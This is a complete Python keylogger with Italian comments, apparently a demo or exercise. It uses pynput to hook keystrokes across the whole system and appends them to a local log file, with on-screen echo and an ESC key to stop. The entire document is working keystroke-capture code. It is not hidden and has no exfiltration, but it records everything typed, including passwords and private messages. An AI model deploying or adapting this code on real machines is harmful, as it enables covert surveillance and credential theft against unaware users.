from pynput.keyboard import Key, Listener

# File dove salvare i dati
LOG_FILE = "log_catturato.txt"

def on_press(key):
    """
    Questa funzione viene eseguita AUTOMATICAMENTE 
    ogni volta che premi un tasto.
    """
    
    # 1. Pulizia e formattazione del tasto
    k = str(key).replace("'", "") # Rimuove gli apici extra che pynput aggiunge

    # Gestione tasti speciali per rendere il log leggibile
    if key == Key.space:
        k = " "
    elif key == Key.enter:
        k = "\n"
    elif key == Key.backspace:
        k = " [CANC] "
    elif str(key).startswith("Key."):
        # Altri tasti speciali (Shift, Ctrl, ecc.) li mettiamo tra parentesi
        k = f" [{str(key).split('.')[1].upper()}] "

    # 2. Scrittura su file (Append mode 'a')
    # Apriamo e chiudiamo il file ogni volta per salvare immediatamente
    with open(LOG_FILE, "a") as f:
        f.write(k)
        
    print(f"Intercettato: {k}") # Feedback a video per il test

def on_release(key):
    """
    Funzione per gestire il rilascio del tasto.
    Utile per impostare una condizione di uscita.
    """
    if key == Key.esc:
        print("\n[!] Tasto ESC premuto. Arresto del keylogger.")
        return False # Questo ferma il listener

# 3. Avvio del Listener (Il "Gancio" al sistema operativo)
print(f"[*] Keylogger in ascolto... Scrivi ovunque nel sistema.")
print(f"[*] I dati verranno salvati in '{LOG_FILE}'")
print("[*] Premi ESC per terminare.")

with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()